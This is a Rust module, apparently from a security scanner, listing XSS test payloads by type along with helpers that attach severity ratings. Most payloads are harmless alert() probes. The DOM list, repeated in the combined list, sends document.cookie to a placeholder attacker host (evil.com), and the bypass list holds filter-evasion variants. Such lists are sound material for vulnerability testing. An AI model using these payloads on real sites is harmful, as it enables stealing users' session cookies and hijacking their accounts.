//! XSS payloads for different types of Cross-Site Scripting attacks.
//!
//! This module provides categorized XSS payloads for:
//! - Reflected XSS
//! - DOM-based XSS
//! - Stored XSS
//! - Bypass payloads

use crate::core::scanner::findings::{Confidence, Severity};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum XssContext {
    Url,
    HtmlAttribute,
    JavaScript,
    Css,
    HtmlBody,
    Cookie,
    Header,
    Unknown,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum XssType {
    Reflected,
    Dom,
    Stored,
    Blind,
}

#[derive(Debug, Clone)]
pub struct XssPayload {
    pub payload: String,
    pub description: String,
    pub xss_type: XssType,
    pub context: XssContext,
    pub severity: Severity,
    pub confidence: Confidence,
}

pub const DEFAULT_PAYLOADS: &[(&str, &str)] = &[
    ("<script>alert('XSS')</script>", "Basic script tag"),
    ("<img src=x onerror=alert('XSS')>", "Image onerror"),
    ("<svg onload=alert('XSS')>", "SVG onload"),
    ("javascript:alert('XSS')", "JavaScript URI"),
    ("<body onload=alert('XSS')>", "Body onload"),
    ("\" onmouseover=\"alert('XSS')\"", "Attribute escape"),
    ("'><script>alert('XSS')</script>", "Tag breakout"),
    ("<iframe src=\"javascript:alert('XSS')\">", "Iframe JS URI"),
    ("<input onfocus=alert('XSS') autofocus>", "Input autofocus"),
    ("<details open ontoggle=alert('XSS')>", "Details toggle"),
];

pub const DOM_PAYLOADS: &[(&str, &str)] = &[
    (
        "<script>document.location='http://evil.com/?c='+document.cookie</script>",
        "Cookie exfil via location",
    ),
    (
        "<img src=x onerror=\"eval(atob('YWxlcnQoMSk='))\">",
        "Base64 eval",
    ),
    (
        "<svg/onload=fetch('http://evil.com/'+document.cookie)>",
        "Fetch cookie",
    ),
    (
        "<script>new Image().src='http://evil.com/?c='+document.cookie</script>",
        "Image beacon cookie",
    ),
    (
        "<script>location.href='data:text/html,<script>alert(1)</script>'</script>",
        "Data URI redirect",
    ),
];

pub const STORED_PAYLOADS: &[(&str, &str)] = &[
    ("<script>alert('Stored XSS')</script>", "Basic stored"),
    ("<img src=x onerror=alert('Stored')>", "Image stored"),
    ("<svg/onload=alert('Stored XSS')>", "SVG stored"),
    ("javascript:alert('Stored')", "JS URI stored"),
];

pub const BYPASS_PAYLOADS: &[(&str, &str)] = &[
    ("<ScRiPt>alert('XSS')</ScRiPt>", "Case mix"),
    (
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "String.fromCharCode",
    ),
    (
        "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
        "HTML entity encoding",
    ),
    ("<svg onload=alert(1)>", "SVG without event"),
    ("<body onpageshow=alert(1)>", "onpageshow"),
    (
        "<math><mtext><table><mglyph><svg><mtext><textarea><path><textarea><iframe><math>",
        "Nested bypass",
    ),
    ("<details open ontoggle=alert(1)>", "Details bypass"),
    ("<a href=javascript:alert(1)>click</a>", "Link JS URI"),
    ("%3Cscript%3Ealert(1)%3C/script%3E", "URL encoded"),
    ("<img \"\"\" onerror=alert(1)>", "Extra quotes"),
];

pub const ALL_PAYLOADS: &[(&str, &str)] = &[
    ("<script>alert('XSS')</script>", "Basic script tag"),
    ("<img src=x onerror=alert('XSS')>", "Image onerror"),
    ("<svg onload=alert('XSS')>", "SVG onload"),
    ("javascript:alert('XSS')", "JavaScript URI"),
    ("<body onload=alert('XSS')>", "Body onload"),
    ("\" onmouseover=\"alert('XSS')\"", "Attribute escape"),
    ("'><script>alert('XSS')</script>", "Tag breakout"),
    ("<iframe src=\"javascript:alert('XSS')\">", "Iframe JS URI"),
    ("<input onfocus=alert('XSS') autofocus>", "Input autofocus"),
    ("<details open ontoggle=alert('XSS')>", "Details toggle"),
    (
        "<script>document.location='http://evil.com/?c='+document.cookie</script>",
        "Cookie exfil",
    ),
    (
        "<img src=x onerror=\"eval(atob('YWxlcnQoMSk='))\">",
        "Base64 eval",
    ),
    (
        "<svg/onload=fetch('http://evil.com/'+document.cookie)>",
        "Fetch cookie",
    ),
    (
        "<script>new Image().src='http://evil.com/?c='+document.cookie</script>",
        "Image beacon",
    ),
    (
        "<script>location.href='data:text/html,<script>alert(1)</script>'</script>",
        "Data URI",
    ),
    ("<script>alert('Stored XSS')</script>", "Basic stored"),
    ("<ScRiPt>alert('XSS')</ScRiPt>", "Case mix"),
    (
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "String.fromCharCode",
    ),
    (
        "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
        "HTML entity",
    ),
    ("<svg onload=alert(1)>", "SVG simple"),
    ("<body onpageshow=alert(1)>", "onpageshow"),
    ("<details open ontoggle=alert(1)>", "Details bypass"),
    ("<a href=javascript:alert(1)>click</a>", "Link JS URI"),
    ("%3Cscript%3Ealert(1)%3C/script%3E", "URL encoded"),
    ("<img \"\"\" onerror=alert(1)>", "Extra quotes"),
];

pub fn get_payloads_by_type(xss_type: XssType) -> Vec<(&'static str, &'static str)> {
    match xss_type {
        XssType::Reflected => DEFAULT_PAYLOADS.to_vec(),
        XssType::Dom => DOM_PAYLOADS.to_vec(),
        XssType::Stored => STORED_PAYLOADS.to_vec(),
        XssType::Blind => DEFAULT_PAYLOADS.to_vec(),
    }
}

pub fn get_all_payloads() -> Vec<XssPayload> {
    ALL_PAYLOADS
        .iter()
        .map(|(p, d)| XssPayload {
            payload: p.to_string(),
            description: d.to_string(),
            xss_type: XssType::Reflected,
            context: XssContext::HtmlBody,
            severity: Severity::High,
            confidence: Confidence::Firm,
        })
        .collect()
}

pub fn create_xss_payloads() -> Vec<XssPayload> {
    let mut payloads = Vec::new();
    for (p, d) in ALL_PAYLOADS {
        payloads.push(XssPayload {
            payload: p.to_string(),
            description: d.to_string(),
            xss_type: XssType::Reflected,
            context: XssContext::HtmlBody,
            severity: Severity::High,
            confidence: Confidence::Firm,
        });
    }
    for (p, d) in DOM_PAYLOADS {
        payloads.push(XssPayload {
            payload: p.to_string(),
            description: d.to_string(),
            xss_type: XssType::Dom,
            context: XssContext::JavaScript,
            severity: Severity::High,
            confidence: Confidence::Firm,
        });
    }
    for (p, d) in STORED_PAYLOADS {
        payloads.push(XssPayload {
            payload: p.to_string(),
            description: d.to_string(),
            xss_type: XssType::Stored,
            context: XssContext::HtmlBody,
            severity: Severity::Critical,
            confidence: Confidence::Firm,
        });
    }
    payloads
}
